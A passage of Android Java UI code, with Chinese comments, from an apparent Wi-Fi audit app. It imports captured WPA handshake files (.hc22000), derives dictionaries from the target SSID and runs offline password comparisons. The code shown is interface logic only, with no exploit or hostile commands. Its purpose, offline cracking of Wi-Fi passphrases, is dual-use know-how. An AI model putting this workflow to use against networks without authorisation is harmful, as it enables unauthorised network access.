            // 注意：不能给 addView 传 null 作为 LayoutParams ——
            // 这一版 Android 的 ViewGroup.addViewInner 会走
            // checkLayoutParams(null) -> generateLayoutParams(null) -> new LayoutParams(null)
            // 直接 NPE（真机实测：点审计页即闪退）。第一行用 topGap(0) 而不是 null。
            auditOverviewBox.addView(kvRowTone(r.label, r.value, toneColor(r.tone)),
                    topGap(i == 0 ? 0 : 5));
        }
    }

    private int toneColor(io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Tone t) {
        switch (t) {
            case OK:     return AmberTheme.OK;
            case WARN:   return AmberTheme.WARN;
            case DANGER: return AmberTheme.DANGER;
            case DIM:    return AmberTheme.TEXT_FAINT;
            default:     return TEXT_DIM;
        }
    }

    /** 键值行（值可带语义色）。 */
    private View kvRowTone(String k, String val, int color) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        TextView kk = new TextView(this);
        kk.setText(k);
        kk.setTextSize(AmberTheme.FS_SMALL);
        kk.setTextColor(AmberTheme.TEXT_FAINT);
        kk.setMinWidth(px(76));
        row.addView(kk);
        TextView vv = new TextView(this);
        vv.setText(val);
        vv.setTextSize(AmberTheme.FS_SMALL);
        vv.setTextColor(color);
        vv.setLineSpacing(px(3), 1f);
        row.addView(vv, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        return row;
    }

    /** 状态胶囊。 */
    private TextView chipView(String text, int fg, int bg) {
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(AmberTheme.FS_MICRO);
        t.setTextColor(fg);
        t.setSingleLine(true);
        t.setPadding(px(8), px(4), px(8), px(4));
        t.setBackground(roundBgStatic(bg, AmberTheme.RADIUS_CHIP));
        return t;
    }

    private TextView dimLine(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextSize(AmberTheme.FS_SMALL);
        t.setTextColor(AmberTheme.TEXT_FAINT);
        t.setLineSpacing(px(4), 1f);
        return t;
    }

    // ---- ① 材料卡 ----

    /**
     * 清除当前材料。
     *
     * <p>结果卡**不跟着删** —— 它是历史记录。保留的同时由结果卡顶部的一致性徽标
     * 说明「这条结果与当前选择是什么关系」，所以留着不会造成误读。
     */
    private void clearMaterialAction() {
        workbench.clearMaterial();
        offEntries = null;
        diagOpen.clear();
        lastEntry = null;
        lastReport = null;
        renderAudit();
        Toast.makeText(this, L.s(
                        "已清除材料。下方历史结果仍在，并会标明它与当前选择的关系。",
                        "Material cleared. The history result stays below and states how it "
                                + "relates to your current selection."),
                Toast.LENGTH_LONG).show();
    }

    // ---- ② 诊断卡 ----

    /**
     * 从全部材料里选一条。
     *
     * <p>列表同样有上限（{@link #MAX_PICK_ITEMS}）—— 上万条的对话框和上万张卡片
     * 一样会把界面拖死。超出部分明确写出来，不静默截断。
     */
    private void showAllEntriesPicker() {
        java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> es = safeEntries();
        if (es.isEmpty()) return;
        int shown = Math.min(es.size(), MAX_PICK_ITEMS);
        io.github.wlmosv_png.wpaforge.ui.NetDialog pick =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.f("选择材料（共 %d 条）", "Pick material (%d in total)", es.size()),
                        es.size() > shown
                                ? L.f("列表只列前 %d 条；其余请用材料文件裁剪后再导入。",
                                      "Only the first %d are listed; trim the capture and import "
                                              + "again for the rest.", shown)
                                : null);
        for (int i = 0; i < shown; i++) {
            final int idx = i;
            pick.addItem((i + 1) + ". " + es.get(i).label(), d -> selectMaterialEntry(idx));
        }
        pick.setNegative(L.s("取消", "Cancel"), null);
        pick.show();
    }

    /** 选中一条材料，并把诊断结论同步给工作台。 */
    private void selectMaterialEntry(int index) {
        java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> es = safeEntries();
        if (index < 0 || index >= es.size()) return;
        io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e = es.get(index);
        io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report rep =
                io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.examine(e);
        lastEntry = e;
        lastReport = rep;
        workbench.selectEntry(index, rep.executable, rep.whyNot());
        renderAudit();
    }

    // ---- ③ 字典卡 ----

    /**
     * 当前材料里可用的 SSID（优先已选中的那条）。
     *
     * <p>只接受**合法 UTF-8** 的 SSID：派生逻辑按文本做变形（大小写、数字族、字母族），
     * 而 SSID 是任意字节串 —— 把非 UTF-8（如 GBK 中文）的字节解成 String 再拿去派生，
     * 得到的是乱码产生的无意义候选（还可能是替换字符 U+FFFD），既浪费候选位，
     * 又让用户以为"派生过了"。这种材料我们宁可不提供这个入口，也不产出垃圾。
     */
    private String materialSsid() {
        if (lastEntry != null && lastEntry.ssidExact
                && lastEntry.ssid != null && !lastEntry.ssid.isEmpty()) {
            return lastEntry.ssid;
        }
        for (io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e : safeEntries()) {
            if (e.ssidExact && e.ssid != null && !e.ssid.isEmpty()) return e.ssid;
        }
        return "";
    }

    private java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> safeEntries() {
        return offEntries == null
                ? java.util.Collections
                        .<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry>emptyList()
                : offEntries;
    }

    // ---- ④ 执行卡 ----

    /**
     * 步骤 ④ 的「开始离线校验」。
     *
     * <p>条件不满足时**不静默**：直接把 {@code workbench.blocker()} 的原因弹出来，
     * 并在卡片上高亮同一句话 —— 用户不用猜「为什么按钮按不动」。
     */
    private void startOfflineRun() {
        if (offlineBusy) {
            Toast.makeText(this, L.s("正在比对，先停止或等它结束",
                    "Already running - stop it or wait"), Toast.LENGTH_SHORT).show();
            return;
        }
        String why = workbench.blocker();
        if (!why.isEmpty()) {
            Toast.makeText(this, why, Toast.LENGTH_LONG).show();
            renderAudit();
            return;
        }
        java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> es = safeEntries();
        int idx = workbench.selectedIndex();
        if (idx < 0 || idx >= es.size()) {
            Toast.makeText(this, L.s("请先在第 2 步选一条材料",
                    "Pick an entry in step 2 first"), Toast.LENGTH_LONG).show();
            return;
        }
        runOfflineOne(es.get(idx));
    }

    /**
     * 开始按钮 / 停止按钮 的可用性。
     *
     * <h3>为什么开始按钮不隐藏</h3>
     * 上一版运行时把「开始」设成 {@code GONE}，它下面的「停止」立刻上移顶到同一个
     * 位置上（只差 6dp 上边距）。用户双击「开始」时，第二下正好落在「停止」上 ——
     * 刚起来的任务被立刻取消，用户看到的是"一点开始就自己取消了"。
     * 现在开始按钮**始终占位**（运行中置灰并改文案），两个按钮位置恒定。
     */
    private void refreshOfflineButtons() {
        boolean processBusy = io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.held();
        if (auditStartBtn != null) {
            boolean can = workbench.canStart() && !processBusy;
            auditStartBtn.setVisibility(View.VISIBLE);
            auditStartBtn.setEnabled(can);
            auditStartBtn.setAlpha(can ? 1f : 0.5f);
            auditStartBtn.setText(offlineBusy
                    ? L.s("比对进行中…", "Comparing...")
                    : L.s("开始离线校验", "Run the offline check"));
        }
        if (auditStopBtn != null) {
            auditStopBtn.setVisibility(offlineBusy || processBusy ? View.VISIBLE : View.GONE);
        }
    }

    /**
     * 渲染「上次的比对没有正常结束」的痕迹。
     *
     * <p>运行状态只在内存里，进程被杀后一点痕迹都不剩 —— 重开时用户看到的是
     * **上一次**的结果卡，材料与字典碰巧一样时一致性徽标还会写"可以直接采信"，
     * 与"上次那轮被中断"完全混为一谈。开跑时落一条最小痕迹即可把两者分开。
     */
    private void renderInflight() {
        if (auditInflightBox == null) return;
        auditInflightBox.removeAllViews();
        io.github.wlmosv_png.wpaforge.audit.InflightRun inf =
                io.github.wlmosv_png.wpaforge.OfflineRunStore.loadInflight(this);
        boolean processBusy = io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.held();
        if (inf == null && !processBusy) {
            auditInflightBox.setVisibility(View.GONE);
            return;
        }
        auditInflightBox.setVisibility(View.VISIBLE);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(roundBgStatic(AmberTheme.WARN_BG, AmberTheme.RADIUS_CHIP));
        box.setPadding(px(13), px(11), px(13), px(11));

        TextView t = new TextView(this);
        StringBuilder sb = new StringBuilder();
        if (inf != null) {
            sb.append(L.f("\u26a0 上次的比对没有正常结束：%s 开始",
                    "\u26a0 The last comparison never finished: started %s",
                    fmtStamp(inf.startedAt)));
            if (!inf.materialName.isEmpty()) {
                sb.append(L.s(" · 材料 ", " · material ")).append(inf.materialName);
            }
            if (!inf.dictName.isEmpty()) {
                sb.append(L.s(" · 字典 ", " · dictionary ")).append(inf.dictName);
            }
            sb.append(L.s("\n很可能是应用被系统回收了。下面的结果卡是在那之前跑的那一次，"
                            + "不是这一轮的。",
                    "\nThe app was most likely reclaimed by the system. The result card below "
                            + "belongs to the run BEFORE that one."));
        }
        if (processBusy) {
            if (sb.length() > 0) sb.append('\n');
            sb.append(L.s("\u26a0 进程内仍有比对在运行（可能来自上一次会话的界面实例）。",
                    "\u26a0 A comparison is still running in this process (possibly started by a "
                            + "previous activity instance)."));
        }
        t.setText(sb.toString());
        t.setTextSize(AmberTheme.FS_SMALL);
        t.setTextColor(AmberTheme.WARN);
        t.setLineSpacing(px(4), 1f);
        box.addView(t);

        Button clear = rowActionPlain(L.s("清除这条痕迹", "Clear this marker"));
        clear.setTextColor(ACCENT);
        clear.setOnClickListener(v -> {
            io.github.wlmosv_png.wpaforge.OfflineRunStore.clearInflight(this);
            renderInflight();
            renderRunCard();
        });
        box.addView(clear);
        auditInflightBox.addView(box);
    }


    // ---------------------------------------------------------------- 运行记录

    /** 频道条 + 记录列表（一条记录一行）。 */
    private void renderChannelRecords() {
        renderChannelChips();
        if (auditRecBox == null) return;
        String empty;
        switch (logChannel) {
            case STRENGTH: empty = L.s("尚无记录。输入一个口令点「评估」。",
                    "No records yet. Type a passphrase and hit Check."); break;
            case DICT: empty = L.s("尚无记录。加载 / 生成 / 派生字典后会记在这里。",
                    "No records yet. Loading, generating or deriving a dictionary logs here."); break;
            case OTHER: empty = L.s("尚无记录。", "No records yet."); break;
            default: empty = L.s("尚无记录。导入材料跑一次，这里会按「时间 · 状态 · 对象 · 结果」记录。",
                    "No records yet. Import material and run once."); break;
        }
        renderRecords(runLog.channel(logChannel), auditRecBox, auditLogScroll, empty);
    }

    private void renderChannelChips() {
        if (auditChanStrip == null) return;
        auditChanStrip.removeAllViews();
        final io.github.wlmosv_png.wpaforge.audit.RunLog.Op[] ops = {
                io.github.wlmosv_png.wpaforge.audit.RunLog.Op.OFFLINE,
                io.github.wlmosv_png.wpaforge.audit.RunLog.Op.STRENGTH,
                io.github.wlmosv_png.wpaforge.audit.RunLog.Op.DICT,
                io.github.wlmosv_png.wpaforge.audit.RunLog.Op.OTHER
        };
        String[] names = {
                L.s("离线校验", "Offline"), L.s("口令强度", "Strength"),
                L.s("字典操作", "Dictionary"), L.s("其他", "Other")
        };
        for (int i = 0; i < ops.length; i++) {
            final io.github.wlmosv_png.wpaforge.audit.RunLog.Op op = ops[i];
            boolean on = op == logChannel;
            TextView chip = chipView(names[i] + " " + runLog.channel(op).size(),
                    on ? ON_ACCENT : AmberTheme.TEXT_DIM,
                    on ? ACCENT : AmberTheme.CARD_2);
            chip.setGravity(Gravity.CENTER);
            chip.setOnClickListener(v -> {
                logChannel = op;
                renderChannelRecords();
            });
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
            if (i > 0) lp.leftMargin = px(5);
            auditChanStrip.addView(chip, lp);
        }
    }

    /**
     * 材料卡：摘要一行 + 材料列表（整行可点 = 选中并展开）。
     *
     * <p>上一版每条材料配了两条整行大按钮（「展开详情」「选这条做离线校验」），
     * 一份两条记录的文件就多出四行按钮，页面立刻散掉。现在合成一个动作：
     * **点那一行 = 选中它并且展开它的字段**；再点一次收起。
     */
    private void renderMaterialCard() {
        if (auditMatBox == null || auditDiagBox == null) return;
        auditMatBox.removeAllViews();
        auditDiagBox.removeAllViews();

        boolean imported = workbench.materialImported();
        boolean failed = !workbench.materialProblem().isEmpty();

        if (auditImportBtn != null) {
            auditImportBtn.setText(imported || failed
                    ? L.s("更换材料", "Change material")
                    : L.s("导入材料（.hc22000 / .22000）",
                          "Import material (.hc22000 / .22000)"));
        }
        if (auditClearMatBtn != null) {
            auditClearMatBtn.setVisibility(imported || failed ? View.VISIBLE : View.GONE);
        }

        if (!imported && !failed) {
            auditMatBox.addView(dimLine(L.s("还没有导入材料。",
                    "No material imported yet.")));
            return;
        }

        if (failed) {
            LinearLayout box = new LinearLayout(this);
            box.setOrientation(LinearLayout.VERTICAL);
            box.setBackground(roundBgStatic(AmberTheme.DANGER_BG, AmberTheme.RADIUS_CHIP));
            box.setPadding(px(13), px(12), px(13), px(12));
            TextView n = new TextView(this);
            n.setText(workbench.materialName().isEmpty()
                    ? L.s("(未选择文件)", "(no file)") : workbench.materialName());
            n.setTextSize(AmberTheme.FS_BODY);
            n.setTextColor(TEXT);
            box.addView(n);
            box.addView(kvRowTone(L.s("读取失败", "Read failed"),
                    workbench.materialProblem(), AmberTheme.DANGER), topGap(5));
            auditMatBox.addView(box);
            return;
        }

        // ---- 摘要：这份文件是什么、什么时候进来的 ----
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackground(roundBgStatic(AmberTheme.CARD_2, AmberTheme.RADIUS_CHIP));
        box.setPadding(px(13), px(12), px(13), px(12));

        TextView title = new TextView(this);
        title.setText(workbench.materialName());
        title.setTextSize(AmberTheme.FS_ACTION);
        title.setTextColor(TEXT);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        title.setSingleLine(true);
        title.setEllipsize(TextUtils.TruncateAt.END);
        box.addView(title);

        TextView meta = new TextView(this);
        meta.setText(workbench.materialRecords() + L.s(" 条", " entries")
                + "  \u00b7  PMKID " + workbench.materialPmkid()
                + " / EAPOL " + workbench.materialEapol()
                + "  \u00b7  " + fmtStamp(workbench.materialAt()));
        meta.setTextSize(AmberTheme.FS_SMALL);
        meta.setTextColor(AmberTheme.TEXT_DIM);
        meta.setTypeface(Typeface.MONOSPACE);
        box.addView(meta, topGap(4));

        TextView meta2 = new TextView(this);
        meta2.setText(fmtBytes(workbench.materialBytes())
                + L.s("  \u00b7  SHA-256 ", "  \u00b7  SHA-256 ")
                + shortId(workbench.materialSha256()));
        meta2.setTextSize(AmberTheme.FS_SMALL);
        meta2.setTextColor(AmberTheme.TEXT_FAINT);
        meta2.setTypeface(Typeface.MONOSPACE);
        box.addView(meta2, topGap(2));
        auditMatBox.addView(box);

        // ---- 列表：每条一行，整行可点 ----
        java.util.List<io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry> es = safeEntries();
        int drawn = Math.min(es.size(), MAX_DIAG_CARDS);
        for (int i = 0; i < drawn; i++) {
            auditDiagBox.addView(materialRow(i, es.get(i)), topGap(6));
        }
        if (es.size() > drawn) {
            auditDiagBox.addView(dimLine(L.f(
                    "共 %d 条材料，这里只画前 %d 条。离线校验用你点中的那一条。",
                    "%d entries in total; only the first %d are shown here. The check uses the "
                            + "one you tap.", es.size(), drawn)), topGap(6));
            Button more = rowAction(L.f("从全部 %d 条里选一条…",
                    "Pick from all %d entries…", es.size()));
            more.setOnClickListener(v -> showAllEntriesPicker());
            auditDiagBox.addView(more);
        }
    }

    /** 一条材料：紧凑单行（标题 / 副标题 / 状态胶囊 / 展开箭头），整行可点。 */
    private View materialRow(final int idx, io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e) {
        io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report rep =
                io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.examine(e);
        boolean ok = rep.executable;
        boolean unsupported = rep.status()
                == io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Status.UNSUPPORTED;
        boolean selected = workbench.selectedIndex() == idx;
        final boolean open = diagOpen.contains(Integer.valueOf(idx));

        LinearLayout wrap = new LinearLayout(this);
        wrap.setOrientation(LinearLayout.VERTICAL);
        wrap.setBackground(roundBgStatic(selected ? AmberTheme.ACCENT_BG : AmberTheme.CARD_2,
                AmberTheme.RADIUS_CHIP));

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(px(12), px(10), px(12), px(10));

        // 选中标记用一条 3dp 琥珀竖条：比整行换色更省视觉重量，也不影响可读性。
        View bar = new View(this);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(px(3), px(32));
        blp.rightMargin = px(11);
        bar.setLayoutParams(blp);
        bar.setBackgroundColor(selected ? ACCENT : 0x00000000);
        row.addView(bar);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        TextView t1 = new TextView(this);
        t1.setText((idx + 1) + ". " + (e.isPmkid() ? "PMKID" : "EAPOL")
                + "  \u00b7  " + e.ssidLabel());
        t1.setTextSize(AmberTheme.FS_BODY);
        t1.setTextColor(TEXT);
        t1.setSingleLine(true);
        t1.setEllipsize(TextUtils.TruncateAt.END);
        col.addView(t1);
        TextView t2 = new TextView(this);
        t2.setText("AP " + io.github.wlmosv_png.wpaforge.audit.Hc22000.hexMac(e.apMac)
                + (ok ? "" : L.s("   \u00b7  ", "   \u00b7  ") + firstIssue(rep)));
        t2.setTextSize(AmberTheme.FS_SMALL);
        t2.setTextColor(ok ? AmberTheme.TEXT_FAINT : AmberTheme.WARN);
        t2.setSingleLine(true);
        t2.setEllipsize(TextUtils.TruncateAt.END);
        col.addView(t2, topGap(2));
        row.addView(col, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        row.addView(chipView(rep.statusLabel(),
                ok ? AmberTheme.OK : (unsupported ? AmberTheme.TEXT_FAINT : AmberTheme.WARN),
                ok ? AmberTheme.OK_BG : AmberTheme.WARN_BG));

        TextView arrow = new TextView(this);
        arrow.setText(open ? "\u2303" : "\u2304");
        arrow.setTextSize(AmberTheme.FS_TITLE);
        arrow.setTextColor(AmberTheme.TEXT_FAINT);
        arrow.setPadding(px(10), 0, 0, 0);
        row.addView(arrow);
        wrap.addView(row);

        if (open) {
            LinearLayout facts = new LinearLayout(this);
            facts.setOrientation(LinearLayout.VERTICAL);
            facts.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
            facts.setPadding(px(11), px(10), px(11), px(10));
            for (String[] f : rep.facts) {
                facts.addView(kvRowTone(f[0], f[1], TEXT_DIM), topGap(3));
            }
            for (String w : rep.warnings) {
                facts.addView(kvRowTone(L.s("警告", "Warning"), w, AmberTheme.WARN), topGap(3));
            }
            if (!rep.executable) {
                facts.addView(kvRowTone(L.s("为什么不能跑", "Blocked by"),
                        rep.whyNot(), AmberTheme.WARN), topGap(3));
            }
            LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            flp.leftMargin = px(12);
            flp.rightMargin = px(12);
            flp.bottomMargin = px(11);
            wrap.addView(facts, flp);
        }

        wrap.setOnClickListener(v -> onMaterialRowTap(idx));
        return wrap;
    }

    /** 第一条问题（折叠态只露一条，展开态在字段表里给全）。 */
    private static String firstIssue(io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report r) {
        if (r.warnings != null && !r.warnings.isEmpty()) return r.warnings.get(0);
        String w = r.whyNot();
        if (w.isEmpty()) return "";
        // 2026-12-05：blocker 之间的分隔符现在跟语言走（中文「；」/ 英文 "; "），
        // 这里必须两种都认，否则英文界面下折叠行会把所有问题挤成一整条。
        int cut = w.indexOf('\uff1b');
        int cutAscii = w.indexOf("; ");
        if (cut < 0) cut = cutAscii;
        else if (cutAscii >= 0 && cutAscii < cut) cut = cutAscii;
        return cut > 0 ? w.substring(0, cut) : w;
    }

    /**
     * 点材料那一行：没选中就选中并展开；已选中就切换展开/收起。
     * 一个动作做完「选哪条 + 看细节」，不再要用户点两个按钮。
     */
    private void onMaterialRowTap(int idx) {
        Integer key = Integer.valueOf(idx);
        if (workbench.selectedIndex() != idx) {
            diagOpen.add(key);
            selectMaterialEntry(idx);      // 内含 renderAudit()
            return;
        }
        if (diagOpen.contains(key)) diagOpen.remove(key);
        else diagOpen.add(key);
        renderAudit();
    }

    /** 字典卡：只给「当前是哪本 + 条数 + 指纹」，操作收成三行。 */
    private void renderDictCard() {
        if (auditDictBox == null) return;
        auditDictBox.removeAllViews();
        io.github.wlmosv_png.wpaforge.audit.DictSnapshot s = workbench.dictionary();
        if (auditDictEmptyCta != null) {
            auditDictEmptyCta.removeAllViews();
        }
        if (auditChangeDictBtn != null) {
            // 一本字典都没有时，「更换字典」点进去只能看到空列表 —— 先藏起来，
            // 把位置让给「去字典管理新建 / 导入」。
            auditChangeDictBtn.setVisibility(s.empty() ? View.GONE : View.VISIBLE);
        }
        if (s.empty()) {
            if (auditDictEmptyCta != null) {
                TextView t = new TextView(this);
                t.setText(L.s("还没有字典。可以在字典管理里新建一份、从手机导入一份 txt，"
                                + "或直接加载内置字典。",
                        "No dictionary yet. Create one in dictionary management, import a .txt "
                                + "from the device, or load a built-in list."));
                t.setTextSize(AmberTheme.FS_SMALL);
                t.setTextColor(TEXT_DIM);
                t.setLineSpacing(px(4), 1f);
                t.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
                t.setPadding(px(13), px(11), px(13), px(11));
                auditDictEmptyCta.addView(t);
                Button go = AmberTheme.action(this, dp,
                        L.s("去字典管理新建 / 导入", "Open dictionary management"),
                        AmberTheme.BTN_PRIMARY);
                go.setOnClickListener(v -> openDictManager());
                auditDictEmptyCta.addView(go, topGap(8));
            }
            auditDictBox.addView(dimLine(L.s("当前字典：未选择",
                    "Current dictionary: none")));
        } else {
            TextView name = new TextView(this);
            name.setText(s.name);
            name.setTextSize(AmberTheme.FS_ACTION);
            name.setTextColor(TEXT);
            name.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            name.setSingleLine(true);
            name.setEllipsize(TextUtils.TruncateAt.END);
            auditDictBox.addView(name);

            TextView meta = new TextView(this);
            // **技术信息弱化**（2026-11-21 UI 专项）。
            //
            // 改造前：条数、指纹、路径、SHA-256 同属一段 TEXT_DIM 正文，
            // 技术信息（路径 + 40 位哈希）喧宾夺主，用户找不到「几几条」。
            //
            // 现在拆两段：
            //   第一行 条数 + 指纹 → TEXT_DIM（用户要看的是"多少条"）
            //   第二行 路径 + SHA-256 → TEXT_FAINT（排查时才需要）
            meta.setText(s.count + L.s(" 条", " entries")
                    + "  \u00b7  " + L.s("指纹 ", "id ") + s.fingerprint());
            meta.setTextSize(AmberTheme.FS_SMALL);
            meta.setTextColor(AmberTheme.TEXT_DIM);
            meta.setTypeface(Typeface.MONOSPACE);
            meta.setLineSpacing(px(3), 1f);
            auditDictBox.addView(meta, topGap(4));

            // 技术信息单独一行且更弱：只在排查时需要，不抢主信息的视线。
            TextView tech = new TextView(this);
            tech.setText(s.onDisk()
                    ? s.filePath + "\nSHA-256 " + s.fileId()
                    : L.s("未落盘（仅内存）", "not on disk (in memory only)"));
            tech.setTextSize(AmberTheme.FS_MICRO);
            tech.setTextColor(AmberTheme.TEXT_FAINT);
            tech.setTypeface(Typeface.MONOSPACE);
            tech.setLineSpacing(px(2), 1f);
            auditDictBox.addView(tech, topGap(2));

            TextView src = new TextView(this);
            src.setText(L.s("来源 ", "source ") + auditSourceLabel(s.source)
                    + L.s("  \u00b7  快照 ", "  \u00b7  taken ") + fmtStamp(s.createdAt));
            src.setTextSize(AmberTheme.FS_SMALL);
            src.setTextColor(AmberTheme.TEXT_FAINT);
            auditDictBox.addView(src, topGap(4));
        }
        if (!dictRestoreNote.isEmpty()) {
            TextView n = new TextView(this);
            n.setText(dictRestoreNote);
            n.setTextSize(AmberTheme.FS_SMALL);
            n.setTextColor(AmberTheme.WARN);
            n.setLineSpacing(px(4), 1f);
            n.setBackground(roundBgStatic(AmberTheme.WARN_BG, AmberTheme.RADIUS_CHIP));
            n.setPadding(px(11), px(10), px(11), px(10));
            auditDictBox.addView(n, topGap(8));
        }
        if (auditDeriveMat != null) {
            String ssid = materialSsid();
            if (ssid.isEmpty()) {
                auditDeriveMat.setVisibility(View.GONE);
            } else {
                auditDeriveMat.setVisibility(View.VISIBLE);
                auditMaterialSsid = ssid;
                auditDeriveMat.setText(L.f("按材料的 SSID 派生字典（%s）   \u203a",
                        "Derive from the material's SSID (%s)   \u203a", ssid));
            }
        }
    }

    /** 执行卡：摘要两行 + 进度条 + 一句状态 + 开始/停止。 */
    private void renderRunCard() {
        if (auditRunBox == null) return;
        auditRunBox.removeAllViews();
        io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e = lastEntry;
        io.github.wlmosv_png.wpaforge.audit.DictSnapshot snap = workbench.dictionary();
        boolean picked = workbench.selectedIndex() >= 0 && e != null;

        TextView line1 = new TextView(this);
        line1.setText(L.s("材料  ", "Material  ")
                + (picked ? (e.isPmkid() ? "PMKID" : "EAPOL") + "  \u00b7  "
                        + (e.ssid == null || e.ssid.isEmpty() ? L.s("(无 SSID)", "(no SSID)")
                                                              : e.ssid)
                        : L.s("未选中", "none")));
        line1.setTextSize(AmberTheme.FS_BODY);
        line1.setTextColor(picked ? TEXT : AmberTheme.TEXT_FAINT);
        auditRunBox.addView(line1);

        TextView line2 = new TextView(this);
        line2.setText(L.s("字典  ", "Dictionary  ")
                + (snap.empty() ? L.s("未选择", "none")
                        : snap.name + "  \u00b7  " + snap.count + L.s(" 条", " entries")
                          + "  \u00b7  " + snap.fingerprint()));
        line2.setTextSize(AmberTheme.FS_BODY);
        line2.setTextColor(snap.empty() ? AmberTheme.TEXT_FAINT : TEXT);
        line2.setSingleLine(true);
        line2.setEllipsize(TextUtils.TruncateAt.END);
        auditRunBox.addView(line2, topGap(6));

        TextView line3 = new TextView(this);
        line3.setText(L.s("完整性  ", "Integrity  ") + (picked
                ? (workbench.materialExecutable() ? L.s("可执行", "runnable")
                        : L.s("不完整：", "incomplete: ") + workbench.materialExecReason())
                : L.s("\u2014", "\u2014")));
        line3.setTextSize(AmberTheme.FS_BODY);
        line3.setTextColor(!picked ? AmberTheme.TEXT_FAINT
                : (workbench.materialExecutable() ? AmberTheme.OK : AmberTheme.WARN));
        line3.setSingleLine(true);
        line3.setEllipsize(TextUtils.TruncateAt.END);
        auditRunBox.addView(line3, topGap(6));

        // 进度条只在跑的时候出现（空着一条更碍眼）
        if (auditProgress != null) {
            auditProgress.setVisibility(offlineBusy ? View.VISIBLE : View.GONE);
            if (!offlineBusy) {
                auditProgress.setProgress(0f);
                auditProgress.setText("", "");
                auditProgress.setSubText("");
            }
        }

        renderInflight();

        if (auditBlocker != null) {
            String why = workbench.blocker();
            if (why.isEmpty()
                    && io.github.wlmosv_png.wpaforge.audit.OfflineRunGuard.held()
                    && !offlineBusy) {
                // 进程里还握着运行权但本实例没在跑 —— 通常是上一次会话的实例留下的。
                why = L.s("进程内已有一次比对在运行（可能来自上一次会话）。先点「停止」或清除痕迹。",
                        "A comparison is still running in this process (possibly from a previous "
                                + "session). Stop it or clear the marker first.");
            }
            if (why.isEmpty()) {
                auditBlocker.setText(L.s(
                        "条件已满足，可以开始。完成后结果会固定在下面的结果卡里。",
                        "Ready. When it finishes, the verdict is pinned to the result card "
                                + "below."));
                auditBlocker.setTextColor(AmberTheme.OK);
            } else {
                auditBlocker.setText(why);
                auditBlocker.setTextColor(AmberTheme.WARN);
            }
        }
        refreshOfflineButtons();
    }

    /**
     * 审计页说明（「?」入口）—— 页面上**所有**整段说明都收在这里。
     *
     * <p>分节顺序按「用户会依次产生的疑问」排：
     *   ① 怎么用（四步）② 离线校验是什么 ③ 材料那四种状态什么意思
     *   ④ 结果有几种、各自什么意思 ⑤ 字典指纹/「与当前选择一致」是什么
     *   ⑥ 为什么未命中不等于安全 ⑦ 边界
     */
    private void showAuditHelp() {
        StringBuilder b = new StringBuilder();

        b.append(L.s("① 怎么用（四步）\n"
                        + "1) 导入材料 —— 电脑上抓的握手包（.hc22000 / .22000）\n"
                        + "2) 选一条材料 —— 点材料列表里的那一行就选中了（再点一次看它全部字段）\n"
                        + "3) 选字典 —— 「按目标派生」通常最划算，也可以从字典管理里加载\n"
                        + "4) 开始校验 —— 跑完结果固定在④里，切页/重开都还在\n\n",
                "1) How to use (4 steps)\n"
                        + "1) Import material - a capture made on a desktop (.hc22000 / .22000)\n"
                        + "2) Pick an entry - tap a row in the material list (tap again to see "
                        + "every field)\n"
                        + "3) Pick a dictionary - \"derive from target\" is usually the best value\n"
                        + "4) Run - the verdict is pinned in 4) and survives restarts\n\n"));

        b.append(L.s("② 离线校验是什么\n"
                        + "把材料与你本机字典里的候选口令逐条比对，判断字典里有没有对应密码。\n"
                        + "\u00b7 不需要连接目标 Wi-Fi\n"
                        + "\u00b7 不会向目标网络发起连接请求\n"
                        + "\u00b7 材料和候选口令在本地处理\n"
                        + "\u00b7 找到匹配才表示当前字典里有对应口令\n\n",
                "2) What the offline check is\n"
                        + "Compares the material against every candidate in your local dictionary.\n"
                        + "\u00b7 No connection to the target Wi-Fi\n"
                        + "\u00b7 No request is sent to the target network\n"
                        + "\u00b7 Everything is processed locally\n"
                        + "\u00b7 A match means this dictionary contains the password\n\n"));

        b.append(L.s("③ 材料那四种状态\n"
                        + "\u00b7 可执行 —— 字段齐全且自洽，能跑\n"
